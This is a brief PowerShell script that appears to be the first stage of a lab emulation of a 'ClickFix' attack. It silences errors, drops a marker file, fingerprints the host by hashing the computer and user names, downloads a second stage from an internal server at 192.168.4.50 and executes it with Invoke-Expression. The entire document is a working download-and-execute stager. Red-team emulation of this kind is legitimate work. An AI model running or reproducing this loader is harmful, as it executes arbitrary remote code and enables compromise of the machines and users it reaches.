$ErrorActionPreference='SilentlyContinue'
Set-Content -Path 'C:\Users\Public\clickfix-marker-1.txt' -Value ("$([DateTime]::UtcNow.ToString('o')) lab clickfix stage1")
$md5=[System.Security.Cryptography.MD5]::Create()
$bytes=[Text.Encoding]::UTF8.GetBytes($env:COMPUTERNAME+$env:USERNAME)
$id=([BitConverter]::ToString($md5.ComputeHash($bytes)) -replace '-','').Substring(0,16).ToLower()
$s2=Invoke-RestMethod -UseBasicParsing -Uri "http://192.168.4.50:8080/stage2?id=$id"
Invoke-Expression $s2
